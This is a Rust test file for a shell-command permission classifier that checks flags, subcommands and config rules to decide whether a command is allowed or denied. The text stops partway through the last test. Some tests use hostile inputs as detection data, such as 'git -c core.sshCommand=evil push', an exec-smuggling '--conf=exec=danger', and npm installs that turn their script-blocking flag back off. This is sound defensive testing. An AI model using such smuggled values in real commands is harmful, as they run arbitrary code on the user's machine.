use super::types::DispatchKind;
use super::types::TomlSub;
use super::*;
use crate::parse::Token;
use crate::verdict::{SafetyLevel, Verdict};

fn toks(words: &[&str]) -> Vec<Token> {
    words.iter().map(|s| Token::from_test(s)).collect()
}

pub(crate) fn has_toolchain_selector(cmd: &str) -> bool {
    TOML_REGISTRY.get(canonical_name(cmd)).is_some_and(|spec| match &spec.kind {
        DispatchKind::Policy { policy, .. } => policy.toolchain_selector,
        DispatchKind::Branching { toolchain_selector, .. } => *toolchain_selector,
        _ => false,
    })
}

pub(crate) fn command_can_write(cmd: &str) -> bool {
    let Some(spec) = spec_by_name(cmd) else {
        return true;
    };
    if spec.writes_cwd.is_some_and(|a| a != crate::pathctx::anchor::Anchor::Free) {
        return true;
    }
    if let Some(behavior) = &spec.behavior
        && (behavior.operation != crate::engine::facet::Operation::Observe
            || !matches!(
                behavior.positionals,
                super::types::PositionalRole::None | super::types::PositionalRole::Read | super::types::PositionalRole::PatternThenRead
            )
            || behavior.path_flags.iter().any(|f| f.role == super::types::PathRole::Write))
    {
        return true;
    }
    if crate::pathgate::positional_write_gate(cmd) != crate::pathgate::PositionalWriteGate::None
        || crate::pathgate::declares_write_flag(cmd)
        || !spec.archetype_flags.flags.is_empty()
    {
        return true;
    }
    kind_can_write(&spec.kind)
}

fn kind_can_write(kind: &DispatchKind) -> bool {
    match kind {
        DispatchKind::Policy { level, .. } | DispatchKind::FirstArg { level, .. } | DispatchKind::RequireAny { level, .. } => {
            *level == SafetyLevel::SafeWrite
        }
        DispatchKind::WriteFlagged { .. }
        | DispatchKind::Executor { .. }
        | DispatchKind::Wrapper { .. }
        | DispatchKind::DelegateAfterSeparator(_)
        | DispatchKind::DelegateSkip { .. } => true,
        DispatchKind::VerbChain(v) => v.level == SafetyLevel::SafeWrite,
        DispatchKind::Branching { subs, first_arg_level, .. } => {
            *first_arg_level == SafetyLevel::SafeWrite || subs.iter().any(sub_can_write)
        }
        DispatchKind::Custom { subs, fallback, matrices, .. } => {
            subs.iter().any(sub_can_write)
                || matrices.iter().any(|m| m.level == SafetyLevel::SafeWrite)
                || fallback
                    .as_ref()
                    .is_some_and(|f| f.level == SafetyLevel::SafeWrite || !f.write_flags.is_empty() || f.executor.is_some())
        }
    }
}

fn sub_can_write(sub: &super::types::SubSpec) -> bool {
    sub.writes_cwd.is_some_and(|a| a != crate::pathctx::anchor::Anchor::Free)
        || !sub.output_path_flags.is_empty()
        || sub.profile.is_some()
        || kind_can_write(&sub.kind)
}

// Provenance + archetype validity are enforced at BUILD time (build::assert_sub_provenance),
// reading the TOML — so the research is a validated part of the tree, and mis-authoring fails
// CLOSED at registry load rather than silently under-recording. (This supersedes the earlier
// runtime sweeps; every real command's subs pass this at load. The `assert_rejected`s below
// prove each arm of the check fires; the positive case proves a well-formed profiled sub
// builds.)

#[test]
fn a_profiled_sub_with_full_provenance_builds() {
    let _ = load_one(
        r#"
            [[command]]
            name = "tc"
            [[command.sub]]
            name = "delete"
            profile = "remote-destroy-recoverable"
            fact = "Deletes the remote resource via the API."
            source = "https://example/docs"
            standalone = ["--help"]
            "#,
    );
}

// ── Killing the mutants `cargo mutants` found surviving in build.rs (2026-08-07) ────────────
// Each of these was reachable, load-bearing validation that no test noticed being switched off.

/// `loopback_valued` is only consulted on a PROFILED sub, so declaring it without a `profile`
/// silently does nothing. The whole validator could be replaced with `Ok(())` undetected.
#[test]
fn loopback_valued_without_a_profile_is_rejected() {
    assert_rejected(
        "[[command]]\nname = \"tc\"\n[[command.sub]]\nname = \"ls\"\n\
             loopback_valued = [\"--endpoint-url\"]\n",
        "needs `profile`",
    );
}

/// A structured command's top-level flat fields are DROPPED by the Branching dispatch path, so
/// mixing them is silently ineffective config. The whole validator could be replaced with
/// `Ok(())` undetected.
#[test]
fn flat_fields_mixed_with_subs_are_rejected() {
    assert_rejected(
        "[[command]]\nname = \"tc\"\nstandalone = [\"--all\"]\n\
             [[command.sub]]\nname = \"ls\"\n",
        "mixes flat-style top-level fields",
    );
}

/// THREE matrices, not two, and that is the whole point: the surviving mutant turned
/// `matrix.len() < 2` into `> 2`, which is indistinguishable from the original at exactly two —
/// both fall through to the duplicate check. Only a third matrix separates them, because the
/// mutant then returns early and never looks for the duplicate.
#[test]
fn a_duplicate_parent_action_across_three_matrices_is_rejected() {
    assert_rejected(
        "[[command]]\nname = \"tc\"\n\
             [command.handler_policy.p]\nstandalone = []\n\
             [[command.matrix]]\nparents = [\"alpha\"]\nlevel = \"Inert\"\n\
             [command.matrix.actions]\nlist = \"p\"\n\
             [[command.matrix]]\nparents = [\"beta\"]\nlevel = \"Inert\"\n\
             [command.matrix.actions]\nshow = \"p\"\n\
             [[command.matrix]]\nparents = [\"alpha\"]\nlevel = \"Inert\"\n\
             [command.matrix.actions]\nlist = \"p\"\n",
        "duplicate (parent, action) pair",
    );
}

/// `positionals = "transfer"` without the block that carries the transfer knobs.
#[test]
fn a_transfer_positional_without_its_block_is_rejected() {
    assert_rejected(
        "[[command]]\nname = \"tc\"\nbare = true\n\
             [command.behavior]\noperation = \"create\"\npositionals = \"transfer\"\n",
        "requires a [command.behavior.transfer] block",
    );
}

/// And the converse arm: the transfer block carried by a non-transfer positional role.
#[test]
fn a_transfer_block_without_the_transfer_positional_is_rejected() {
    assert_rejected(
        "[[command]]\nname = \"tc\"\nbare = true\n\
             [command.behavior]\noperation = \"create\"\npositionals = \"read\"\n\
             [command.behavior.transfer]\nsource = \"relocate\"\n",
        "only valid with positionals",
    );
}

/// `when_absent` classifies on the flag's ABSENCE and `value_prefix` on its value, so a flag
/// cannot carry both. The surviving mutant deleted the `!`, inverting the check.
#[test]
fn a_classifying_flag_with_both_when_absent_and_value_prefix_is_rejected() {
    assert_rejected(
        "[[command]]\nname = \"tc\"\nbare = true\n\
             [[command.flag]]\nname = \"--view\"\nclassifies = \"decrypt-read\"\n\
             fact = \"x\"\nsource = \"y\"\nwhen_absent = true\nvalue_prefix = \"v\"\n",
        "mutually exclusive",
    );
}

/// A blank `judgment` on a classifying flag is rejected, and a real one still BUILDS.
///
/// Both halves are needed and neither existed: every other flag test omits `judgment`, so the
/// `Option` is `None` and `is_none_or` short-circuits before reaching the predicate at all. The
/// surviving mutant deleted the `!` inside it, which inverts the rule — a legitimate judgment
/// would be refused and a blank one accepted — and nothing noticed, because nothing supplied a
/// judgment in either state.
#[test]
fn a_classifying_flag_judgment_must_be_non_blank_when_present() {
    assert_rejected(
        "[[command]]\nname = \"tc\"\nbare = true\n\
             [[command.flag]]\nname = \"--view\"\nclassifies = \"decrypt-read\"\n\
             fact = \"x\"\nsource = \"y\"\njudgment = \"   \"\n",
        "must not be blank",
    );
    let spec = load_one(
        "[[command]]\nname = \"tc\"\nbare = true\n\
             [[command.flag]]\nname = \"--view\"\nclassifies = \"decrypt-read\"\n\
             fact = \"x\"\nsource = \"y\"\njudgment = \"deliberate: reading it is the point\"\n",
    );
    assert_eq!(spec.name, "tc");
}

/// The candidate-under-glob detector must fire for an EXACT first_arg token, not only a glob.
///
/// `first_arg_matches` treats a pattern without a trailing `*` as an exact token, and mutation
/// testing showed `==` could become `!=` there undetected — the existing coverage exercised only
/// the `get-*` arm. That inversion silently disables the detector, and what the detector prevents
/// is a deny→allow inversion: a `candidate` sub is REMOVED from the registry, so if a sibling
/// pattern still matches its name the token falls through and AUTO-APPROVES.
#[test]
fn the_candidate_under_glob_guard_fires_for_an_exact_first_arg_token() {
    assert_rejected(
        "[[command]]\nname = \"tc\"\nfirst_arg = [\"getsecret\"]\n\
             [[command.sub]]\nname = \"getsecret\"\ncandidate = true\n",
        "AUTO-APPROVE",
    );
}

/// A `candidate` sub is dropped by `filter_candidates`, and its NESTED subs go with it — dead
/// data wearing the shape of configuration. `filter_candidates` rejects that, and until now
/// nothing held it to it: disabling the check outright left all 4504 tests passing, found by
/// mutation-testing the validator during adversarial review. Its own comment records that the
/// case was red-demoed when written, but the demo was never left behind as a test.
#[test]
fn a_candidate_sub_may_not_declare_nested_subs() {
    assert_rejected(
        "[[command]]\nname = \"tc\"\n[[command.sub]]\nname = \"grp\"\ncandidate = true\n\
             [[command.sub.sub]]\nname = \"inner\"\n",
        "nested subs are dead",
    );
}

#[test]
fn a_profiled_sub_without_a_fact_is_rejected() {
    assert_rejected(
        "[[command]]\nname = \"tc\"\n[[command.sub]]\nname = \"delete\"\n\
             profile = \"remote-destroy-recoverable\"\nsource = \"https://example/docs\"\n",
        "requires a `fact`",
    );
}

#[test]
fn a_sub_with_an_unknown_profile_is_rejected() {
    assert_rejected(
        "[[command]]\nname = \"tc\"\n[[command.sub]]\nname = \"delete\"\n\
             profile = \"remote-destroy-typo\"\nfact = \"x\"\nsource = \"y\"\n",
        "is not a known archetype",
    );
}

#[test]
fn a_candidate_shadowed_by_a_sibling_glob_is_rejected() {
    // `get-secret-value` is candidate=true (meant to DENY) but matches the `get-*` glob → it
    // would fall through the candidate filter and auto-approve. The #4 footgun; must fail closed.
    assert_rejected(
        "[[command]]\nname = \"tc\"\nfirst_arg = [\"get-*\", \"list-*\"]\n\
             [[command.sub]]\nname = \"get-secret-value\"\ncandidate = true\n",
        "AUTO-APPROVE",
    );
}

#[test]
fn a_candidate_not_matching_the_glob_is_fine() {
    // A candidate whose name does NOT match the glob is safe — it denies as intended.
    load_one(
        "[[command]]\nname = \"tc\"\nfirst_arg = [\"describe-*\"]\n\
             [[command.sub]]\nname = \"delete-thing\"\ncandidate = true\n",
    );
}

#[test]
fn an_escalating_flag_without_a_source_is_rejected() {
    assert_rejected(
        "[[command]]\nname = \"tc\"\n[[command.sub]]\nname = \"push\"\n\
             profile = \"vcs-sync\"\nfact = \"x\"\nsource = \"y\"\n\
             [[command.sub.flag]]\nname = \"--force\"\n\
             classifies = \"remote-destroy-irreversible\"\nfact = \"z\"\n",
        "requires a `source`",
    );
}

/// The valued-flag-by-value escalator: a `value_prefix` flag escalates ONLY when its value
/// matches — so one valued flag is benign for most values and dangerous for a specific key
/// (the `git -c core.sshCommand=…` = exec pattern). A bare flag still escalates on presence.
#[test]
fn value_prefix_flags_escalate_only_on_a_matching_value() {
    use super::types::FlagProvenance;
    let c_flag = FlagProvenance {
        name: "-c".into(),
        classifies: "unclassified".into(),
        value_prefix: Some("core.sshCommand=".into()),
        when_absent: false,
    };
    let esc = |words: &[&str]| super::flag_escalates(&toks(words), &c_flag);
    assert!(esc(&["git", "-c", "core.sshCommand=evil", "push"]), "dangerous key → escalate");
    assert!(!esc(&["git", "-c", "color.ui=false", "log"]), "benign key → no escalate");
    assert!(!esc(&["git", "-c", "log"]), "flag without the matching value → no escalate");
    assert!(!esc(&["git", "push"]), "flag absent → no escalate");

    // glued `--flag=VALUE` form matches too
    let glued =
        FlagProvenance { name: "--conf".into(), classifies: "unclassified".into(), value_prefix: Some("exec=".into()), when_absent: false };
    assert!(super::flag_escalates(&toks(&["x", "--conf=exec=danger"]), &glued));
    assert!(!super::flag_escalates(&toks(&["x", "--conf=safe=ok"]), &glued));

    // a bare flag (no value_prefix) still escalates on mere presence
    let bare =
        FlagProvenance { name: "--force".into(), classifies: "remote-destroy-irreversible".into(), value_prefix: None, when_absent: false };
    assert!(super::flag_escalates(&toks(&["git", "push", "--force"]), &bare));
    assert!(!super::flag_escalates(&toks(&["git", "push"]), &bare));

    // `when_absent`: a SAFETY flag whose ABSENCE escalates (`npm ci` without `--ignore-scripts`).
    let safety =
        FlagProvenance { name: "--ignore-scripts".into(), classifies: "supply-chain-build".into(), value_prefix: None, when_absent: true };
    assert!(super::flag_escalates(&toks(&["npm", "ci"]), &safety), "flag ABSENT → escalate");
    assert!(!super::flag_escalates(&toks(&["npm", "ci", "--ignore-scripts"]), &safety), "flag present → no escalate");
    // a re-enabling spelling must NOT masquerade as the safety flag (the fail-open the review found).
    assert!(super::flag_escalates(&toks(&["npm", "ci", "--ignore-scripts=false"]), &safety), "=false re-enables → escalate");
    assert!(super::flag_escalates(&toks(&["npm", "ci", "--ignore-scripts=0"]), &safety), "=0 re-enables → escalate");
    assert!(super::flag_escalates(&toks(&["npm", "ci", "--no-ignore-scripts"]), &safety), "--no- form → escalate");
    assert!(!super::flag_escalates(&toks(&["npm", "ci", "--ignore-scripts=true"]), &safety), "=true → no escalate");
}

/// `flag_present` must be CLUSTER-aware for short flags — the flag allowlist cluster-expands, so a
/// classifying short flag hidden in `-da`/`-vd` must still be seen (else a clustering tool with a
/// `[[command.flag]]` classifier could evade). But a glued VALUE (`-o=decrypted`) must NOT match
/// the flag char, so only the boolean-letter run before `=` is scanned. Long flags don't cluster.
#[test]
fn flag_present_is_cluster_aware_for_short_flags() {
    let p = |words: &[&str], flag: &str| super::flag_present(&toks(words), flag);
    // exact + cluster hits
    assert!(p(&["age", "-d", "f"], "-d"));
    assert!(p(&["age", "-da", "f"], "-d"), "cluster -da contains -d");
    assert!(p(&["age", "-vd", "f"], "-d"), "cluster -vd contains -d");
    assert!(p(&["gpg", "-vdk", "f"], "-d"));
    // a glued VALUE containing the char must NOT match (only the pre-`=` run is scanned)
    assert!(!p(&["age", "-o=decrypted.age", "-e"], "-d"), "value after = is not the flag run");
    assert!(!p(&["age", "-e", "-a", "f"], "-d"), "no d in the cluster");
    // long flags never cluster-match
    assert!(!p(&["x", "-abc"], "--decrypt"));
    assert!(p(&["x", "--decrypt", "f"], "--decrypt"));
}

/// Regression: a profiled sub must deny via the LEGACY path too, not just the engine. A global
/// flag before the subcommand (`git -c … push`, `git -C … push`) makes the engine's sub walk stop
/// early → it abstains → legacy dispatches the profiled sub, which MUST still deny (it's above the
/// auto-approve line). Was a fail-open: `git -c color.ui=false push` auto-approved.
#[test]
fn a_profiled_sub_denies_via_legacy_when_the_engine_abstains() {
    for cmd in ["git -c color.ui=false push", "git -c color.ui=false push origin main", "git -C /tmp push"] {
        assert_eq!(crate::command_verdict(cmd), Verdict::Denied, "{cmd} must deny via legacy");
    }
    // a read sub with a benign global flag still auto-approves — the fix is scoped to profiled subs
    assert!(crate::command_verdict("git -c color.ui=false log").is_allowed(), "reads unaffected");
}

fn load_one(toml_str: &str) -> CommandSpec {
    let mut specs = load_toml(toml_str, "test").expect("valid test definition");
    assert_eq!(specs.len(), 1);
    specs.remove(0)
}

/// Assert a definition is REJECTED, and that the stated reason is why.
///
/// These were `#[should_panic(expected = …)]` until `load_toml` started returning the reason
/// instead of panicking it. That worked, but only indirectly: the panic came from `load_one`'s
/// `.expect()`, whose message embeds the `Err` via `{:?}`, so each `expected =` fragment was
/// being matched against a DEBUG-ESCAPED string. Any fragment containing a quote or a newline
/// would have silently stopped matching, and the test names claimed a panic that no longer
/// happens. Reading the error directly removes both problems and lets the assertion say which
/// of the two failures occurred — accepted when it should not have been, or rejected for an
/// unrelated reason.
#[track_caller]
pub(super) fn assert_rejected(toml_str: &str, expected: &str) {
    match load_toml(toml_str, "test") {
        Ok(specs) => {
            panic!("definition was ACCEPTED ({} spec(s)); expected rejection naming {expected:?}", specs.len())
        }
        Err(why) => assert!(why.contains(expected), "rejected, but not for the stated reason — wanted {expected:?}, got:\n{why}"),
    }
}

// Flat commands

#[test]
fn flat_bare_allowed() {
    let spec = load_one(
        r#"
            [[command]]
            name = "wc"
            bare = true
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["wc"]), &spec), Verdict::Allowed(SafetyLevel::Inert));
}

#[test]
fn flat_bare_denied_when_false() {
    let spec = load_one(
        r#"
            [[command]]
            name = "grep"
            bare = false
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["grep"]), &spec), Verdict::Denied);
}

#[test]
fn flat_standalone_flag() {
    let spec = load_one(
        r#"
            [[command]]
            name = "wc"
            bare = true
            standalone = ["-l", "--lines"]
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["wc", "-l", "file.txt"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
}

#[test]
fn flat_unknown_flag_rejected() {
    let spec = load_one(
        r#"
            [[command]]
            name = "wc"
            standalone = ["-l"]
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["wc", "--evil"]), &spec), Verdict::Denied);
}

#[test]
fn flat_valued_flag_space() {
    let spec = load_one(
        r#"
            [[command]]
            name = "grep"
            bare = false
            valued = ["--max-count", "-m"]
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["grep", "--max-count", "5", "pattern"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
}

#[test]
fn flat_valued_flag_eq() {
    let spec = load_one(
        r#"
            [[command]]
            name = "grep"
            bare = false
            valued = ["--max-count"]
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["grep", "--max-count=5", "pattern"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
}

#[test]
fn flat_combined_short_flags() {
    let spec = load_one(
        r#"
            [[command]]
            name = "grep"
            bare = false
            standalone = ["-r", "-n", "-i"]
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["grep", "-rni", "pattern", "."]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
}

#[test]
fn flat_combined_short_unknown_rejected() {
    let spec = load_one(
        r#"
            [[command]]
            name = "grep"
            bare = false
            standalone = ["-r", "-n"]
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["grep", "-rnz", "pattern"]), &spec), Verdict::Denied,);
}

#[test]
fn flat_combined_short_with_valued_last() {
    let spec = load_one(
        r#"
            [[command]]
            name = "grep"
            bare = false
            standalone = ["-r", "-n"]
            valued = ["-m"]
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["grep", "-rnm", "5", "pattern"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
}

#[test]
fn flat_double_dash_stops_flag_checking() {
    let spec = load_one(
        r#"
            [[command]]
            name = "grep"
            bare = false
            standalone = ["-r"]
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["grep", "-r", "--", "--not-a-flag", "file"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
}

#[test]
fn flat_max_positional_enforced() {
    let spec = load_one(
        r#"
            [[command]]
            name = "uniq"
            bare = true
            max_positional = 1
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["uniq", "a"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
    assert_eq!(dispatch_spec(&toks(&["uniq", "a", "b"]), &spec), Verdict::Denied,);
}

#[test]
fn flat_max_positional_after_double_dash() {
    let spec = load_one(
        r#"
            [[command]]
            name = "uniq"
            bare = true
            max_positional = 1
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["uniq", "--", "a", "b"]), &spec), Verdict::Denied,);
}

#[test]
fn flat_tolerate_unknown_long() {
    let spec = load_one(
        r#"
            [[command]]
            name = "echo"
            bare = true
            tolerate_unknown_long = true
            standalone = ["-n", "-e"]
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["echo", "--unknown", "hello"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
}

#[test]
fn legacy_positional_style_is_rejected() {
    assert_rejected(
        r#"
            [[command]]
            name = "demo-legacy"
            bare = true
            positional_style = true
        "#,
        "positional_style` was removed",
    );
}

#[test]
fn flat_level_safe_read() {
    let spec = load_one(
        r#"
            [[command]]
            name = "cargo"
            level = "SafeRead"
            bare = true
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["cargo"]), &spec), Verdict::Allowed(SafetyLevel::SafeRead),);
}

#[test]
fn flat_level_safe_write() {
    let spec = load_one(
        r#"
            [[command]]
            name = "cargo"
            level = "SafeWrite"
            bare = true
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["cargo"]), &spec), Verdict::Allowed(SafetyLevel::SafeWrite),);
}

// Structured commands with subcommands

#[test]
fn structured_bare_rejected() {
    let spec = load_one(
        r#"
            [[command]]
            name = "cargo"
            bare_flags = ["--help"]

            [[command.sub]]
            name = "build"
            level = "SafeWrite"
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["cargo"]), &spec), Verdict::Denied);
}

#[test]
fn structured_bare_flag() {
    let spec = load_one(
        r#"
            [[command]]
            name = "cargo"
            bare_flags = ["--help", "-h"]

            [[command.sub]]
            name = "build"
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["cargo", "--help"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
}

#[test]
fn structured_bare_flag_with_extra_rejected() {
    let spec = load_one(
        r#"
            [[command]]
            name = "cargo"
            bare_flags = ["--help"]

            [[command.sub]]
            name = "build"
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["cargo", "--help", "extra"]), &spec), Verdict::Denied,);
}

#[test]
fn structured_help_denied_when_not_in_bare_flags() {
    let spec = load_one(
        r#"
            [[command]]
            name = "tea"
            bare_flags = ["--version", "-v"]

            [[command.sub]]
            name = "whoami"
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["tea", "--help"]), &spec), Verdict::Denied,);
    assert_eq!(dispatch_spec(&toks(&["tea", "-h"]), &spec), Verdict::Denied,);
}

#[test]
fn structured_help_allowed_when_in_bare_flags() {
    let spec = load_one(
        r#"
            [[command]]
            name = "cargo"
            bare_flags = ["--help", "-h"]

            [[command.sub]]
            name = "build"
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["cargo", "--help"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
    assert_eq!(dispatch_spec(&toks(&["cargo", "-h"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
}

#[test]
fn nested_help_allowed_without_bare_flags() {
    let spec = load_one(
        r#"
            [[command]]
            name = "tool"

            [[command.sub]]
            name = "config"

            [[command.sub.sub]]
            name = "get"
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["tool", "config", "--help"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
    assert_eq!(dispatch_spec(&toks(&["tool", "config", "-h"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
}

#[test]
fn nested_help_with_trailing_denied() {
    let spec = load_one(
        r#"
            [[command]]
            name = "tool"

            [[command.sub]]
            name = "config"

            [[command.sub.sub]]
            name = "get"
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["tool", "config", "--help", "extra"]), &spec), Verdict::Denied,);
}

#[test]
fn structured_unknown_sub_rejected() {
    let spec = load_one(
        r#"
            [[command]]
            name = "cargo"

            [[command.sub]]
            name = "build"
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["cargo", "deploy"]), &spec), Verdict::Denied,);
}

#[test]
fn structured_sub_policy() {
    let spec = load_one(
        r#"
            [[command]]
            name = "cargo"

            [[command.sub]]
            name = "test"
            level = "SafeRead"
            standalone = ["--release", "-h"]
            valued = ["--jobs", "-j"]
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["cargo", "test", "--release", "-j", "4"]), &spec), Verdict::Allowed(SafetyLevel::SafeRead),);
}

#[test]
fn structured_sub_unknown_flag_rejected() {
    let spec = load_one(
        r#"
            [[command]]
            name = "cargo"

            [[command.sub]]
            name = "test"
            standalone = ["--release"]
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["cargo", "test", "--evil"]), &spec), Verdict::Denied,);
}

// Guarded subcommands

#[test]
fn guarded_with_guard() {
    let spec = load_one(
        r#"
            [[command]]
            name = "cargo"

            [[command.sub]]
            name = "fmt"
            guard = "--check"
            standalone = ["--all", "--check", "-h"]
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["cargo", "fmt", "--check"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
}

#[test]
fn guarded_without_guard_rejected() {
    let spec = load_one(
        r#"
            [[command]]
            name = "cargo"

            [[command.sub]]
            name = "fmt"
            guard = "--check"
            standalone = ["--all", "--check"]
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["cargo", "fmt"]), &spec), Verdict::Denied,);
}

#[test]
fn guarded_with_short_form() {
    let spec = load_one(
        r#"
            [[command]]
            name = "cargo"

            [[command.sub]]
            name = "package"
            guard = "--list"
            guard_short = "-l"
            standalone = ["--list", "-l"]
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["cargo", "package", "-l"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
}

#[test]
fn guarded_with_eq_syntax() {
    let spec = load_one(
        r#"
            [[command]]
            name = "tool"

            [[command.sub]]
            name = "sub"
            guard = "--mode"
            valued = ["--mode"]
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["tool", "sub", "--mode=check"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
}

#[test]
fn guarded_short_eq_does_not_satisfy_guard() {
    let spec = load_one(
        r#"
            [[command]]
            name = "cargo"

            [[command.sub]]
            name = "package"
            guard = "--list"
            guard_short = "-l"
            standalone = ["--list", "-l"]
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["cargo", "package", "-l=foo"]), &spec), Verdict::Denied,);
}

#[test]
fn guarded_long_eq_satisfies_guard() {
    let spec = load_one(
        r#"
            [[command]]
            name = "cargo"

            [[command.sub]]
            name = "package"
            guard = "--list"
            guard_short = "-l"
            valued = ["--list"]
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["cargo", "package", "--list=all"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
}

#[test]
fn guarded_help_positional_allowed() {
    let spec = load_one(
        r#"
            [[command]]
            name = "cargo"

            [[command.sub]]
            name = "fmt"
            guard = "--check"
            standalone = ["--all", "--check"]
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["cargo", "fmt", "--help"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
    assert_eq!(dispatch_spec(&toks(&["cargo", "fmt", "-h"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
    assert_eq!(dispatch_spec(&toks(&["cargo", "fmt", "help"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
}

// Nested subcommands

#[test]
fn nested_sub() {
    let spec = load_one(
        r#"
            [[command]]
            name = "mise"

            [[command.sub]]
            name = "config"

            [[command.sub.sub]]
            name = "get"
            standalone = ["--help", "-h"]

            [[command.sub.sub]]
            name = "list"
            standalone = ["--help", "-h"]
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["mise", "config", "get"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
    assert_eq!(dispatch_spec(&toks(&["mise", "config", "delete"]), &spec), Verdict::Denied,);
}

#[test]
fn nested_bare_rejected() {
    let spec = load_one(
        r#"
            [[command]]
            name = "mise"

            [[command.sub]]
            name = "config"

            [[command.sub.sub]]
            name = "get"
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["mise", "config"]), &spec), Verdict::Denied,);
}

// Nested with nested_bare = true

#[test]
fn nested_bare_allowed_when_flag_set() {
    let spec = load_one(
        r#"
            [[command]]
            name = "mise"

            [[command.sub]]
            name = "settings"
            nested_bare = true

            [[command.sub.sub]]
            name = "get"
            standalone = ["--help", "-h", "-q", "-v"]

            [[command.sub.sub]]
            name = "list"
            standalone = ["--help", "-h", "-q", "-v"]
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["mise", "settings"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
}

#[test]
fn nested_bare_help_allowed() {
    let spec = load_one(
        r#"
            [[command]]
            name = "mise"

            [[command.sub]]
            name = "settings"
            nested_bare = true

            [[command.sub.sub]]
            name = "get"
            standalone = ["--help", "-h"]
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["mise", "settings", "--help"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
    assert_eq!(dispatch_spec(&toks(&["mise", "settings", "-h"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
}

#[test]
fn nested_bare_still_dispatches_to_subs() {
    let spec = load_one(
        r#"
            [[command]]
            name = "mise"

            [[command.sub]]
            name = "settings"
            nested_bare = true

            [[command.sub.sub]]
            name = "get"
            standalone = ["--help", "-h", "-q", "-v"]

            [[command.sub.sub]]
            name = "list"
            standalone = ["--help", "-h", "-q", "-v"]
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["mise", "settings", "get"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
    assert_eq!(dispatch_spec(&toks(&["mise", "settings", "list"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
    assert_eq!(dispatch_spec(&toks(&["mise", "settings", "get", "-q"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
}

#[test]
fn nested_bare_rejects_unknown_sub() {
    let spec = load_one(
        r#"
            [[command]]
            name = "mise"

            [[command.sub]]
            name = "settings"
            nested_bare = true

            [[command.sub.sub]]
            name = "get"
            standalone = ["--help", "-h"]
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["mise", "settings", "set"]), &spec), Verdict::Denied,);
    assert_eq!(dispatch_spec(&toks(&["mise", "settings", "delete"]), &spec), Verdict::Denied,);
}

#[test]
fn nested_bare_rejects_unknown_flags() {
    let spec = load_one(
        r#"
            [[command]]
            name = "mise"

            [[command.sub]]
            name = "settings"
            nested_bare = true

            [[command.sub.sub]]
            name = "get"
            standalone = ["--help", "-h"]
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["mise", "settings", "--evil"]), &spec), Verdict::Denied,);
}

#[test]
fn nested_bare_false_is_default() {
    let spec = load_one(
        r#"
            [[command]]
            name = "npm"

            [[command.sub]]
            name = "config"

            [[command.sub.sub]]
            name = "get"
            standalone = ["--help", "-h"]
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["npm", "config"]), &spec), Verdict::Denied,);
}

// AllowAll

#[test]
fn allow_all_accepts_anything() {
    let spec = load_one(
        r#"
            [[command]]
            name = "git"

            [[command.sub]]
            name = "help"
            allow_all = true
        "#,
    );
    assert_eq!(dispatch_spec(&toks(&["git", "help"]), &spec), Verdict::Allowed(SafetyLevel::Inert),);
